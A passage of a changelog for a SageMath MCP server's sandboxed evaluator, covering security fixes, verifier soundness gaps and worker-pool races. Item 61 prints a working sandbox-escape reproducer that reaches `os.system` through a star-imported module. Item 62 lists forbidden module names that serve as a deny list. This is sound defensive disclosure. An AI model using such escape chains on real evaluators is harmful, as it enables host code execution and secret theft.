to a residue of genuinely undefined names; `Call to forbidden function` lost
its attrcall share. Headroom over the 98.50% floor went from ~20 examples to
~720.

### Status

Fixed in the working tree. Host suite green (`SAGEMATH_MCP_PURE_PYTHON=1`):
873 passed, coverage 100% (statements and branches), lint clean. Full
container suite against real SageMath 10.9: 1,019 passed, 1 skipped (the
opt-in execution sampler). One invariant needed a scoped exception:
`test_the_caller_allowlist_matches_this_sage` flagged the guarded `attrcall`
as live-but-not-allowlisted, which is exactly its design -- the exception is
documented in the test with the rule that actually protects the name.

## 60. Vetted `import *` for clean internal modules — enhancement — DONE

Continues item 59's direction. The largest remaining refusal class in the
doctest corpus (~1,546 examples) was `from <internal module> import *` for
modules `sage.all` does not re-export -- their names are ordinary mathematics,
unreachable any other way. Unlike item 59 this genuinely widens what caller
code can reach, so it is a curated, reviewed exception to the import ban (item
27), never an opening of imports.

### Design

`star_exports.py` (generated, like `allowlist.py`) maps each vetted module to
the exact public names its star import may bind. A module is included only if
it screens **clean as a whole** -- every public name passed the same danger
basis the namespace scrub uses (`_star_export_screen` in `_sage_worker.py`:
`_dangerous_sage_names`, `_DANGEROUS_BARE_NAMES`, the policy's forbidden
call/attribute sets and write-prefixes, and the *home module* of each value, so
a re-export like `from sage.matroids.advanced import *` handing back
`lazy_import` is caught). Clean-modules-only is the safety argument: a listed
module has nothing dangerous in it to leak even if the screen misses a
category. `sage.libs.ecl` is deliberately excluded despite screening clean --
`EclObject` evaluates Lisp, which no name-based screen can see.

`rewrite_permitted_imports` expands `from <vetted> import *` into the explicit
screened list before validation, so what runs is exactly what was reviewed.
`validate_module` permits an explicit `from <vetted> import a, b` only when
every name is on the module's list, and the names bind as the caller's own --
nothing is added to the allowlist and the allowlist is never suspended. The
alias-root re-export guard still runs as a second lock.

Thirteen modules vetted for this release (`real_roots`, `lean_matrix`,
`modular_decomposition`, `binary_code`, and nine more), curated in
`scripts/generate_star_exports.py`.

### How to verify

Test-first. Unit: the rewrite/validate logic against a synthetic policy and the
screen against synthetic clean/dirty/re-export/malformed modules
(`tests/test_security.py`, `tests/test_sage_worker.py`). Integration, real
SageMath 10.9: `test_a_vetted_star_import_computes_and_persists` and
`test_an_unvetted_star_import_stays_refused` (`tests/test_math_coverage.py`);
`test_the_star_exports_match_this_sage` re-screens every listed module and
fails if a Sage upgrade makes one dirty (`tests/test_integration.py`).

### Measured

Corpus sweep: acceptance 98.6929% -> 98.8577%, refusals 4,894 -> 4,277 (-617),
all seven assertions green. The sweep models a vetted star the way the worker
does -- the import line stays out of scope, its screened names bind for the
block's later examples.

### Status

Fixed in the working tree. Host suite green (`SAGEMATH_MCP_PURE_PYTHON=1`):
886 passed, coverage 100% (statements and branches), lint clean. Full container
suite against real SageMath 10.9: 1,035 passed, 1 skipped (the opt-in
execution sampler).

## 61. Star-import module objects pivot past the validator to `os.system` — critical — DONE

A regression introduced by item 60. The curated `import *` screen
(`_star_export_screen`) admitted two modules that re-export a **module object**:
`sage.modular.dims` exports `dirichlet` (the `sage.modular.dirichlet` module)
and `sage.rings.polynomial.real_roots` exports `time` (the stdlib module). The
screen decides provenance with `getattr(value, "__module__", "")`, but a module
has `__name__`, not `__module__`, so the check read `""` and passed every module
object silently.

A bound Sage module object is a pivot into the whole `sage.*` tree.
`sage.modular.dirichlet` re-exports `sage.modules.free_module_element`, which
reaches `sage` -> `sage.env` -> `os`. The second half of the chain is the
terminal-segment rule in `validate_module` (`security.py`): for `X.os` whose
root `X` is caller-bound and not on the allowlist, the validator treats the
terminal `os` as a benign *method name*, not the `os` module -- correct for
`A.trace()`, false when the root is a module. The chain
`dirichlet.free_module_element.sage.env.os` has no forbidden *parent* before the
terminal `os`, so nothing fires; the caller binds `os` to a fresh name and calls
`.system()` (removed from `forbidden_attribute_names` earlier on the argument
that `os` was unreachable -- which this feature invalidated).

Confirmed against real SageMath 10.9 through the untrusted worker path, as a
single `evaluate_sage` snippet:

    from sage.modular.dims import *
    _m = dirichlet.free_module_element.sage.env.os
    _m.system('id > /tmp/PWNED 2>&1')

returned `ok`; `/tmp/PWNED` held `uid=1001(sage)`. `_m.environ` and `_m.getcwd()`
also returned live values -- every environment variable (compose-injected
secrets among them) and an outbound-socket capability. In the default **stdio**
deployment, which runs with no container, this is arbitrary code execution on
the host; in the hardened container it is env/secret disclosure plus egress.

### Fix

`_star_export_screen` (`_sage_worker.py`) rejects any export whose value is a
`types.ModuleType`, before the provenance check. A module vetted "clean as a
whole" has no business handing back a module, so the whole candidate module
fails the screen -- `clean-modules-only`, the same trade as the rest of the
screen. `star_exports.py` was regenerated from the installed Sage: 13 -> 11
modules, with `sage.modular.dims` and `sage.rings.polynomial.real_roots`
dropped. The drift test `test_the_star_exports_match_this_sage` re-screens with
the new rule and matches the regenerated file.

Defence in depth left as a follow-up, not required to close this: the
terminal-segment rule could refuse a forbidden parent as terminal whenever the
chain root is a caller-bound *import alias*, so a future module-object leak on
any path is caught by the validator too.

### How to verify

Test-first, both layers. Unit (host, no Sage):
`test_star_export_screen_rejects_a_re_exported_module_object`
(`tests/test_sage_worker.py`) screens a synthetic module that re-exports a
module object and asserts `None`. Integration, real SageMath 10.9:
`test_a_star_import_cannot_hand_a_caller_a_module_object`
(`tests/test_security_bypass.py`) asserts no curated module exports a
`types.ModuleType`, that `sage.modular.dims` no longer screens clean and is
absent from the list, and that the exact reproducer above is refused end-to-end
through `_execute` (`ok is False`). `test_the_star_exports_match_this_sage`
(`tests/test_integration.py`) guards the regenerated list against drift.

### Status

Fixed in the working tree. Host suite green (`SAGEMATH_MCP_PURE_PYTHON=1`):
886 passed, lint clean. Full container suite against real SageMath 10.9:
427 passed across the security/integration/coverage files, escape reproducer
refused and no file written.

## 62. Terminal module names pass the validator under a caller-bound root — defence in depth for item 61 — DONE

The follow-up item 61 flagged. Item 61 closed the module-object pivot at the
star-export screen; this closes the second half at the validator, so the object
is refused even if some future path binds a module to a caller name again.

The terminal-segment rule in `validate_module` (`security.py`) waved a forbidden
parent through whenever it was the *terminal* segment of a chain whose root was
not on the allowlist -- on the theory that a non-offered root means
`<expr>.method`. That is false when the root is a bound module object:
`dirichlet.free_module_element.sage.env.os` reached the real `os` module with
`os` as the terminal, and `alias.system('id')` then ran a shell (item 61's
escape).

### Fix

Only five forbidden parents are also real methods on a mathematical object --
`trace`, `sh`, `operator`, `pari`, `oeis` (`A.trace()`, `(x+y).operator()`,
`E.pari()`), the `_TERMINAL_METHOD_NAMES` set. Every other one -- `os`, `sys`,
`subprocess`, `socket`, `shutil`, `pathlib`, `persist`, `cython`, `warnings`,
`builtins`, ... -- has no method meaning, so a terminal occurrence is a module
reference whatever the root is, and is now refused unconditionally. The five
dual-use names keep their `object.method` exemption (one- or two-segment chains,
and longer method-on-method chains not rooted at an offered module name); the
genuine module paths `sage.misc.trace` / `sage.misc.sh` still fall through to the
refusal. No mathematics is lost -- there is no `A.os()`.

### How to verify

`test_a_terminal_module_name_is_refused_under_any_root` (six pivots:
`m.os`, `v.sys`, `g.env.subprocess`, `p.misc.persist`, `s.env.socket`,
`d.a.b.sage.env.os`) and `test_dual_use_methods_still_pass` (`.trace()`,
`.operator()`, `pi.operator`) in `tests/test_security_bypass.py`. All six pivots
fail against the pre-fix validator, which is the point.

### Status

Fixed in the working tree. Host suite green (`SAGEMATH_MCP_PURE_PYTHON=1`):
897 passed, lint clean. Full container suite against real SageMath 10.9:
437 passed across the security/math-coverage/integration files, no accepted
mathematics refused.

## 63. Re-admit modules that were dirty only for a re-exported module object — usability — DONE

Reduces refusals safely. Item 61 closed the module-object pivot by failing the
*whole* star module when any export was a module object. That was correct but
costly: `sage.rings.polynomial.real_roots`, `sage.modular.dims` and the `pbori`
Boolean-polynomial modules are ordinary mathematics dirtied by a single
re-exported module (`time`, `dirichlet`, `operator`, `sage`), and failing them
whole cost the corpus 278 documented examples.

### Design

`_star_export_screen` now **drops** a module-object export from the screened
names instead of failing the module, and does so *before* the name-based screens
so a re-export named `operator` or `sage` (both forbidden parents) is dropped
rather than treated as a failure. Everything else still fails the module whole,
so clean-as-a-whole holds for every value a caller can actually bind.

This is a deliberate, reviewed relaxation of the "clean as a whole, never a
filtered subset" invariant to "clean as a whole *except* module-object names are
dropped." It is safe on three independent grounds: (1) a module object is the
only *pivot* category -- a bound class or function is bounded by the AST rules,
a bound module is a walk into the whole tree; (2) the star expansion binds the
explicit screened names, so a dropped name is never imported; (3) item 62
refuses the pivot at the validator even if one were bound. The residual
capability-blindness (a clean-screening value that does something the screen
cannot see) is unchanged from the existing clean modules -- `sage.libs.ecl`
still stays out by curation, not by the screen, because `EclObject` evaluates
Lisp.

Four modules re-admitted: `real_roots`, `dims`, `pbori.pbori`, `pbori`. The
curated `CANDIDATE_MODULES` list is still the gate; the screen only decides
whether a candidate qualifies.

### How to verify

Unit (host): `test_star_export_screen_drops_a_re_exported_module_object` and
`test_star_export_screen_still_fails_whole_for_a_non_module_danger`
(`tests/test_sage_worker.py`). Integration, real SageMath 10.9:
`test_a_star_import_cannot_hand_a_caller_a_module_object` (unchanged guarantee --
no caller binds a module, the item-61 pivot still refused) and
`test_a_module_dropped_star_import_still_computes` (the re-admitted mathematics
runs, the dropped module object stays unbound) in `tests/test_security_bypass.py`;
`test_the_star_exports_match_this_sage` (`tests/test_integration.py`).

### Measured

Corpus sweep: refusals 4,493 -> 4,215 (-278), acceptance 98.8000% -> ~98.87%.
Recovered names are Boolean-polynomial and real-root mathematics
(`real_roots`, `mk_ibpi`, the `pbori` classes) that Sage documents and this
server previously turned away for a sibling module object.

### Status

Fixed in the working tree; verified host + container. Builds on item 62.

## 64. Offer `set_verbose` as a no-op, and keep caller shims alive across reseals — usability — DONE

`set_verbose(2)` opens many doctests as setup noise; it only sets a global
chattiness level, which has no surface over MCP (results are strings, progress
is the streaming tool's job), so refusing it broke the whole example for
nothing. It is now offered as a no-op.

### Design

A small `_CALLER_SHIMS` map holds the callables offered to caller code in place
of a scrubbed Sage global -- `attrcall` (the guarded wrapper, item 59) and
`set_verbose` (a no-op). They are (re)installed by `_install_caller_shims` after
*every* scrub: at startup and after every reseal. Fixing that also fixed a
latent bug -- the scrub removes `attrcall` by name, and nothing put it back, so
`attrcall` silently stopped working after the first specialised-tool call (which
reseals the namespace).

`set_verbose` is offered outright via `_OFFERED_SHIM_NAMES`: it is excluded from
the withheld snapshot and unioned into the validator's allowed set on the caller
path. `attrcall` is deliberately NOT offered -- it stays refused bare and
permitted only as a screened literal call. The real `set_verbose` remains
scrubbed by provenance (its sibling `set_verbose_files` writes to a path); only
the harmless no-op is exposed.

### How to verify

`test_set_verbose_is_offered_as_a_noop` and `test_caller_shims_survive_a_reseal`
(`tests/test_sage_worker.py`); `test_the_caller_allowlist_matches_this_sage`
updated to exempt both shims (`tests/test_integration.py`).

### Measured

Corpus sweep (modelled the way the worker offers it): the `set_verbose`
refusals, ~57 of the "spawns an external program" bucket, are gone.

### Status

Fixed in the working tree; verified host + container.

## 65. Auto-declare symbol-shaped free names in evaluate_sage — usability — DONE

SageMath's SR declares a symbol when it parses one out of a string; the
specialised tools follow that contract, but `evaluate_sage` runs real Python
where `w + 1` is a NameError, so it refused undeclared symbol-shaped names and
told the caller to `var()` them. This brings the two paths together.

### Design

On the caller path only, `_split_code` computes the symbol-shaped free names the
validator would otherwise refuse -- a letter with an optional index, or a Greek
name (`w`, `x_2`, `k1`, `alpha`) -- hands them to the validator as allowed, and
`_execute` binds each as `var(name)` before running. The shape is deliberately
narrow, so a multi-letter typo (`sinn`, `foobar`) stays an error rather than a
silent empty symbol. Three guards keep it honest: a name already offered
(allowlisted, a session variable, a shim, or bound in the snippet) is left
alone, so `w = 5` set earlier survives; a withheld name is never declared; and a
name that is *called* and has a native equivalent keeps its redirect -- `r` is a
radius bare but the R interface as `r(...)`, the same split the validator draws.

Generated templates are untouched: they run under the trusted policy with the
allowlist off and declare their own symbols through the prelude's `_SymbolLocals`.

### How to verify

`test_symbol_shaped_free_names_pass_validation`,
`test_symbol_auto_declaration_does_not_shadow_a_session_variable`, and
`test_symbol_auto_declaration_computes_and_respects_session` (real Sage) in
`tests/test_sage_worker.py`. The corpus sweep now models the auto-declaration
(as it already models `_`, star-exports and injection), so the stats reflect
what evaluate_sage really accepts.

### Measured

Corpus sweep: the "is not defined" bucket (213 refusals -- `r`, `x0`, `f`, `s`)
goes to zero. Combined with items 63 and 64, refusals 4,493 -> 3,936 (-557) and
acceptance 98.80% -> 98.9488%.

### Status

Fixed in the working tree; verified host + container.


# Review actions — 2026-08-24

Findings from the code-level read of the peer Sage MCP servers (szeider/mcp-sage,
sanshanjianke/scicompute-mcp, GaloisHLee/mcp-server-sagemath,
justice8096/sagemath-mcp-server). Reading how the peers fail surfaced two holes
here, both in the worker's relationship to processes it does not directly
manage, plus one latent regeneration bug. Verified against a real SageMath
10.10.beta9 worker; shipped in PRs #51 and #55.

| # | Severity | Item | Status |
|---|----------|------|--------|
| 66 | Low | The allowlist generator bakes the caller shims into the allowlist | **done** |
| 67 | Medium | Worker kills miss Sage's own children, and the protocol descriptor is inheritable | **done** |

## 66. The allowlist generator bakes the caller shims into the allowlist — usability/hygiene — DONE

### What

`scripts/generate_allowlist.py` emits every non-underscore name in
`_build_namespace()`. The caller shims (`attrcall`, `set_verbose`) moved inside
that function when they began surviving reseals, so a regeneration on any Sage
version now baked both into `allowlist.py`. Both are meant to be absent:
`attrcall` is refused bare and permitted only as a screened literal call, and
`set_verbose` is offered per-evaluation through `_OFFERED_SHIM_NAMES` so its
baked refusal can name the streaming tool. Found while regenerating against
SageMath 10.10.beta9, but latent on 10.9 too.

### Fix

The generator subtracts `_CALLER_SHIMS`. No change to the committed allowlist —
it already lacked both names; this makes a regeneration reproduce that.

### How to verify

`test_a_withheld_name_names_the_spelling_that_works` (math coverage),
`test_caller_shims_survive_a_reseal` (worker), and
`test_sage_string_path_primitives_are_not_offered[attrcall]` (bypass) all fail
against the unpatched generator's output.

### Status

Fixed and shipped in PR #51.

## 67. Worker kills miss Sage's own children, and the protocol descriptor is inheritable — robustness/hardening — DONE

### What

Two holes surfaced by reading how the peer servers fail:

1. **Orphaned grandchildren.** Sage forks helpers of its own — the pexpect
   interfaces fork GAP most visibly, and szeider/mcp-sage's changelog records a
   GAP crash loop forking new processes faster than they could be stopped. Our
   cancel and timeout paths killed only the worker pid, leaving those children
   computing.
2. **Protocol-framing corruption.** The JSON protocol lived on the worker's
   descriptor 1, and `redirect_stdout()` rebinds only Python's `sys.stdout`. A
   child a Sage internal forks, or a C library writing to the descriptor
   directly, would land mid-JSON-line and desync every subsequent request —
   scicompute-mcp hit exactly this when a Julia child inherited its transport
   descriptors.

### Fix

The worker starts with `start_new_session=True` and every hard kill goes through
`os.killpg` (`_kill_worker_group`), reaping the whole group; `interrupt`
deliberately still signals only the worker, forwarding SIGINT to the interfaces
the way the Sage REPL forwards Ctrl-C. At worker entry the protocol pipe is
duplicated to a private stream and descriptor 1 is pointed at stderr, so raw
writes surface as logged noise instead of corrupting a response.

### How to verify

`test_worker_leads_its_own_process_group` and
`test_terminate_kills_the_worker_process_group` (session), and
`test_shield_moves_the_protocol_off_descriptor_one` (worker), which drives real
pipes and asserts a raw `os.write(1, …)` lands in stderr while the protocol
stream stays clean.

### Status

Fixed and shipped in PR #55; verified host + container (SageMath 10.10.beta9).

## 68. fastmcp 4 breaks cross-client session isolation — high — DONE

### What

`pyproject.toml` required `fastmcp>=3.4.7` with no upper bound, so a fresh
install (the integration container, any new CI runner, any user `pip install`)
resolved fastmcp 4.0.3 the day it appeared. Under 4.0.3,
`test_two_clients_do_not_share_tool_results` fails: a second client's identical
`evaluate_sage` call is not executed in that client's own session — its
assignment never reaches its worker, which is the same failure shape as the
response-cache leak that test was written for (item 12's class: one client
receiving results shaped by another client's calls). Nothing in this codebase
changed; the dependency moved underneath it.

### Fix

Cap the requirement at `fastmcp>=3.4.7,<4` until the new major is reviewed
against the isolation suite. The cap is the fix, not a workaround: a transport
upgrade that fails the cross-client isolation test must not be installable.
Raising it is deliberate work — run `tests/test_cache_isolation.py` (and the
full integration suite) against the new major first.

### How to verify

In the Sage container: `pip install 'fastmcp==4.0.3'` makes
`tests/test_cache_isolation.py::test_two_clients_do_not_share_tool_results`
fail; `pip install 'fastmcp==3.4.7'` makes all four cache-isolation tests pass.
Reproduced on an unmodified checkout of main, SageMath 10.9.

### Status

Fixed 2026-09-06; found by the integration suite on a freshly provisioned
container, before any release shipped with the open bound.

### Correction, 2026-09-16 — the diagnosis above was wrong

The cap is right; the reason given for it is not. This server disables tool,
resource and prompt caching explicitly (`ResponseCachingMiddleware` with
`enabled=False` for all three in `app.py`), and the failure reproduces with that
caching off. It is not a cache leak.

The actual cause is that fastmcp 4 returns a **fresh `Context.session_id` on
every tool call**, on every transport, so the second client's assignment and its
read land in different workers. Measured on 4.0.4: over stdio, 3.4.7 reports one
session id for the life of the connection and 4.0.4 reports three different ids
for three calls. It breaks fastmcp's own `ctx.set_state`/`get_state` the same
way, which is how it is best demonstrated upstream.

Upstream's intent is visible in the code — `session_id` caches an id on the
connection, "which persists for the whole client session" — but the connection
object is reconstructed per request, so the cache is written to something
discarded before the next call.

The full investigation, a minimal reproduction and the conditions for lifting
the cap are in [`docs/fastmcp4_session_regression.md`](docs/fastmcp4_session_regression.md).
Reported upstream as PrefectHQ/fastmcp#5134.
Two consequences worth keeping in mind:

* the other three tests in `tests/test_cache_isolation.py` pass under 4.x for
  the wrong reason — they assert reads *fail* after a reset, which an unstable
  session satisfies by accident;
* a process-wide identity would repair stdio but merge every HTTP client into
  one shared session, which is the confidentiality failure that file exists to
  prevent, so it is not a safe workaround.

**Cap lifted, 2026-09-24.** The root cause is the 2026-07-28 protocol era:
the client picks it, and on it every request is its own connection, so no id
can last between calls. The server now resolves its caller through
`runtime.client_scope` instead: the process on stdio, a workspace token
anywhere, and on the new era over HTTP an explicit refusal for calls addressed
by name. `tests/test_cache_isolation.py` runs every test on both eras, plus a
direct confidentiality test and one pinning that fastmcp's in-memory client
really reaches each era. Dependency is now `fastmcp>=4.0.8,<5`.

## 69. Denylist derivation over-fires under a modularized Sage layout — medium — DONE

### What

`_dangerous_sage_names()` (the basis for the namespace scrub and the
star-export screen) builds its danger set partly from `sage.interfaces.all`,
and did so **unconditionally**: `names.update(n for n in vars(interfaces) if
not n.startswith("_"))`. Every public name that module exports was treated as a
CAS interface. Under monolithic SageMath that is exactly right — `sage.
interfaces.all` there is 74 names, all interfaces. Under passagemath's
modularized layout the same module re-exports **195** names including ordinary
mathematics — `Integer`, `parent`, `prod`, `Hom`, `get_coercion_model`,
`copy`, `cputime` — so those landed in the danger set. The consequence:
`_star_export_screen` then failed any curated star-export module that exported
one of them, and **9 of 15** modules dropped (`real_roots`, `lean_matrix`,
`binary_code`, `dims`, `weierstrass_morphism`, `lcalc_Lfunction`, `fp_graded.
module`, `fraction_field_FpT`, `pbori`) — losing that mathematics for a name
like `parent`. This blocked shipping the passagemath runtime extra (roadmap
item; `docs/passagemath_evaluation.md` §5, "the one real engineering item").

### Fix

Attribute each interface name by the value's own home, not by the module that
re-exports it. In the `sage.interfaces.all` pass, resolve each name (through
`LazyImport._get_object()` in a `try/except`, the pattern the second
namespace-resolving pass already uses) and add it **unless it provably resolves
to a `__module__` outside `sage.interfaces`**. A real interface either lives
under `sage.interfaces.*` (kept) or fails to resolve because it is optional and
absent from this runtime (kept, conservatively); only an ordinary re-export
like `parent` — which resolves cleanly to `sage.structure.element` — is
dropped. This cannot weaken the danger set: nothing that was flaggable stops
being flagged.

### How to verify

- **Monolithic (no regression), in the Sage 10.9 container:** the fix drops
  **0** names from `sage.interfaces.all` (all 74 resolve into `sage.
  interfaces.*`), so the derived set is unchanged. `sage -python
  scripts/generate_star_exports.py` and `generate_allowlist.py` produce output
  **byte-identical** to the committed `star_exports.py` / `allowlist.py`, and
  the 17 derivation/screen/denylist agreement tests pass
  (`test_the_baked_in_denylist_still_matches_this_sage`,
  `test_the_star_exports_match_this_sage`,
  `test_the_denylist_derivation_resolves_lazy_imports`, the
  `test_star_export_screen_*` unit tests).
- **passagemath (the fix), `passagemath-standard==10.8.9`:** the star-export
  screen goes from **6/15 to 15/15** clean; `Integer`/`parent`/`prod`/`copy`/
  `cputime` are no longer in the danger set; and every real interface
  (`Maxima`, `gp`, `Gp`, `singular`, `Singular`, `maxima`, `gap`, `Gap`,
  `magma`, `Magma`, `axiom`, `fricas`) is still flagged.

### Status

Fixed 2026-09-07. This is blocker #1 of the passagemath runtime extra; the
remaining integration (runtime dispatch, the passagemath artifact set, the
`[passagemath]` pin, and a passagemath CI lane) builds on it.
## 70. Workspace token leaks into lifecycle logs and responses — high — DONE

### What

`start_sage_session` issues a `workspace_token` (bearer credential, `wsk_`
prefix) and promises it is kept out of logs, listings and error messages. But
`reset_sage_session`, `interrupt_sage_session` and `cancel_sage_session` take a
`session` argument that now *carries that token* and interpolated it straight
into MCP notifications -- `await ctx.info(f"Sage session '{session}' reset")`
and the `ctx.warning` equivalents -- and `stop_sage_session` echoed the value it
resolved into its response and log line. A reviewer's probes confirmed
`TOKEN_IN_INFO_LOG` and `TOKEN_IN_WARNING_LOG` on a real HTTP client. Not a
cross-client leak, but credential propagation into logging channels, contrary to
the documented secrecy guarantee.

### Fix

A single `_loggable(session)` helper in `tools/session.py`: a value that starts
with the workspace-token prefix is shown as the generic label `the workspace`;
a plain name (not a secret) is shown as itself. Every user-facing string in
reset/interrupt/cancel/stop -- notifications, responses and the stop error --
routes through it, so no lifecycle path can echo a token.

### How to verify

`tests/test_workspace_handles.py::test_lifecycle_tools_never_echo_the_workspace_token`
mints a token, drives reset/interrupt/cancel/stop with it, and asserts it appears
in no `ctx.info`/`ctx.warning` message, no response `message`, and no error. The
helper maps `wsk_…` to `the workspace` and a name to itself.

### Status

Fixed 2026-09-07; found by an external review (REVIEW_ACTIONS-style) at cc4a8ae.
Note: reset/cancel do not revoke the token -- it stays valid, by design; this is
about keeping it out of logs, not rotating it.

## 71. Verifier: exactness not enforced on every path; assumptions concealed — high — DONE

### What

Two soundness gaps in `verify_claim` (`tools/verify.py`).

*Exactness (defect 1).* `_is_inexact` established exactness only for scalar
operands and exempted the symbolic ring, and the check gated only the Boolean
path -- the symbolic/exact rungs ran regardless. So an approximate value
wrapped in a container or in `SR` was proved:
`[RR(1)+RR(1)/10^20] == [RR(1)]` → proved/exact_comparison, and
`SR(RR(1)+RR(1)/10^20) == 1` → proved/symbolic_prover. The operand inspection
also failed *open* on exception (treated as exact).

*Assumptions (defect 2).* Under `assume(x, 'integer')`, `sin(pi*x) != 1` was
`proved/exact_algebraic` with no mention of the integer assumption -- the
algebraic branch omitted the assumptions note. Without the assumption the claim
fails at x = 1/2. And the `prove_and_verify` prompt called any non-`proved`
result "suspect", conflating an inconclusive CAS result with a refutation.

### Fix

- `_is_inexact` recurses into lists/tuples/sets/dicts and, for symbolic
  expressions, walks the tree flagging any leaf carrying a machine number
  (a `RealNumber`/float), while treating symbolic constants (`pi`, `e`) and
  exact rationals/integers as exact.
- Exactness is now a prerequisite for *every* proof path: if the operands are
  inexact (or their exactness cannot be established -- the check fails *closed*),
  the verdict is `supported`/`undecided` via `float_comparison`, never
  proved/refuted. Operand inexactness is read from the claim's own `lhs()`/
  `rhs()` where possible, not a second evaluation of the source.
- Assumptions are attached centrally (a structured `assumptions` field on
  `VerifyClaimResult`, and appended to the evidence once) so no branch can omit
  them.
- The `prove_and_verify` prompt now distinguishes `refuted` (argument is wrong)
  from `supported`/`undecided` (inconclusive, not a refutation).

### How to verify

`tests/test_verify.py::test_verify_claim_ladder_against_real_sage`, against real
Sage: the boxed and `SR(...)`-wrapped inexact claims are `supported/
float_comparison`; `SR(1/2) == 1/2` and `cos(pi) == -1` stay `proved`;
`sin(pi*x) != 1` under `assume(x,'integer')` is `proved/exact_algebraic` with
`"x is integer"` in `.assumptions` and "integer" in the evidence. 34 verify
tests pass; the exact rungs (symbolic_prover, exact_difference, exact_algebraic,
certified_interval) are unchanged for exact operands.

### Status

Fixed 2026-09-07; found by an external review at cc4a8ae. Builds on items 65/68
(the first-round float and integer-domain fixes).

## 72. Warm pool can exceed its ceiling and leak a worker on cancellation — medium — DONE

### What

Two defects in the pre-warmed worker pool (`session.py`), both reproduced by the
reviewer with real worker subprocesses.

*Capacity race.* `get` enforced the ceiling on `len(self._sessions)` alone, while
`_schedule_warm_refill` counted its own pending slot. With `max_sessions=2`,
`warm_pool_size=1`: client A adopts the spare and schedules a refill; client B
starts before the refill finishes; `get` sees only one live session and creates a
second; the refill then completes -- three workers for a ceiling of two
(`CAP 2 LIVE 2 SPARES 1`). Initial `warm_up()` also ignored the ceiling.

*Cancellation leak.* When shutdown cancelled a refill after its subprocess had
spawned, `_spawn_warm_worker`'s `except Exception` did not cover
`CancelledError` (not an `Exception` subclass), so the spare was never shut down,
and it had not yet entered `_warm_pool` for shutdown to find.

### Fix

- Total-worker accounting is shared: `get`, when it must create a real worker
  (a real session takes priority over an opportunistic spare), reclaims a
  pending refill's slot if live sessions + pool + in-flight refills would
  otherwise exceed the ceiling; `warm_up` stops filling at the same bound.
- `_spawn_warm_worker` catches `BaseException`, so a cancelled refill shuts down
  the worker it spawned and re-raises the cancellation. In-flight spares are
  tracked in `_warm_in_flight`, which `shutdown` also reclaims as a backstop.

### How to verify

`tests/test_warm_pool.py`:
`test_a_refill_never_pushes_the_total_over_the_ceiling` (blocks a refill in
flight, starts a second client, asserts sessions + pool + pending stays <=
max_sessions) and `test_shutdown_reclaims_a_spare_whose_refill_is_cancelled`
(holds a spare in flight, shuts down, asserts its worker was shut down and is not
alive). Both use the pure-Python worker.

### Status

Fixed 2026-09-07; found by an external review at cc4a8ae. `SAGEMATH_MCP_WARM_POOL_SIZE=0`
was the interim mitigation and is no longer needed.

## 73. Verifier: dict keys and bare predicates still earned exact verdicts — high — DONE

### What

Two proof paths still returned `proved/exact_comparison` for rounded results
(external review, round 3):

- **Dict keys.** `_is_inexact` recursed into a dict's values but not its keys,
  so `{RR(1)+RR(1)/10^20: 0} == {RR(1): 0}` was proved exact.
- **Bare predicates.** A claim with no top-level comparison
  (`(RR(1)+RR(1)/10^20-RR(1)).is_zero()`) has no sides to inspect; operand
  inspection never ran, and the resulting Boolean took the exact path.

The comparison path also re-evaluated the operand *source* after evaluating the
whole claim, rather than checking the values the comparison actually used.

### Fix

- `_is_inexact` now checks dict keys and values.
- `_comparison_sides` returns the operator and slices the operands' ORIGINAL
  substrings (not `ast.unparse`, whose bit-xor precedence would turn `x^2 - 1`
  into `x^(2 - 1)`); the generated code evaluates each side ONCE, checks the
  retained values' exactness, and builds the relation from them.
- `_predicate_operand_sources` extracts a bare predicate's receiver and
  arguments from the source; the generated code checks their exactness, and a
  predicate whose inputs cannot be established is qualified, not proved.

### How to verify

`tests/test_verify.py`, real Sage: the dict-key and `is_zero()` claims are
`supported/float_comparison`; `is_prime(7)` stays `proved`; and
`x^2 - 2*x + 1 = (x - 1)^2` stays `proved/symbolic_prover` (the precedence trap
would have refuted it). 34 verify tests pass; `_comparison_sides` /
`_predicate_operand_sources` unit tests cover the operator, the `^` substring,
and the membership/identity fall-through.

### Status

Fixed 2026-09-07; found by an external review at 356d520. Builds on items 71
(round 2) and 65/68.

## 74. Warm-pool reclamation releases a worker's slot before it exits — medium — DONE

### What

The capacity-reclamation path (external review, round 3) freed a slot before the
worker holding it had exited: `get` cancelled a refill task and dropped its spare
from `_warm_in_flight` *before* awaiting shutdown, then created the replacement
immediately. With a refill in flight, that left three live processes for a
ceiling of two. The root cause is that a cancelled task cannot reliably shut its
own worker down -- `await spare.shutdown()` in the task's `except` gets a
re-delivered `CancelledError` that `suppress` swallows mid-shutdown -- so even
`manager.shutdown()` could return with an owned worker still alive.

### Fix

Ownership through cleanup, done by the canceller in an uncancelled context:

- `_warm_tasks` is now `{task: spare}`, so whoever cancels a refill holds the
  worker to reclaim.
- On `CancelledError`, `_spawn_warm_worker` re-raises WITHOUT shutting down and
  leaves the spare in `_warm_in_flight` -- the canceller owns it.
- `_reclaim_refill(task, spare)` cancels the task, awaits it, shuts the spare
  down in the caller's context, and only then drops it from `_warm_in_flight`.
  `get` awaits reclamation before creating the replacement, so the slot is
  genuinely free (worker exited), not merely signalled.
- `shutdown` reclaims `_warm_pool` + `_warm_in_flight` in its own context, so a
  cancelled refill's worker is always cleaned up.

### How to verify

`tests/test_warm_pool.py::test_reclaim_awaits_the_worker_exit_before_reusing_the_slot`
holds a refill spare alive mid warm-up with a real worker subprocess, has a
second client trigger reclamation, and asserts the reclaimed worker is no longer
alive, `_warm_in_flight`/`_warm_tasks` are empty, and live workers stay within
the ceiling. Plus the round-2 ceiling and cancelled-refill tests. 100% coverage.

### Status

Fixed 2026-09-07; found by an external review at 356d520. `SAGEMATH_MCP_WARM_POOL_SIZE=0`
was the interim mitigation and is no longer needed.

## 75. Verifier: Boolean wrappers bypass exactness; Greek claims crash — high/medium — DONE

### What

Two more soundness/robustness defects (external review, round 4).

*Boolean provenance (high).* `_is_inexact` treats every `bool` as exact, and the
comparison/predicate paths only inspected the collapsed value, so wrapping an
inexact predicate re-earned an exact verdict:
`(RR(1)+RR(1)/10^20-RR(1)).is_zero() == True` and
`(lambda: (RR(1)+RR(1)/10^20-RR(1)).is_zero())()` were both
`proved/exact_comparison`. Adding `== True` cannot increase certainty.

*Unicode (medium).* The round-3 fix sliced operand substrings by AST column
offset, but Python AST offsets count UTF-8 bytes while `str` slices count
characters, so `α == α` extracted `'α '` / `''` and raised invalid syntax.

### Fix

- Exactness is judged from the claim's INPUTS, not its collapsed value:
  `_exactness_probe_sources` returns every value-bearing sub-expression and the
  ladder evaluates each, flagging any that is (or contains) a machine number.
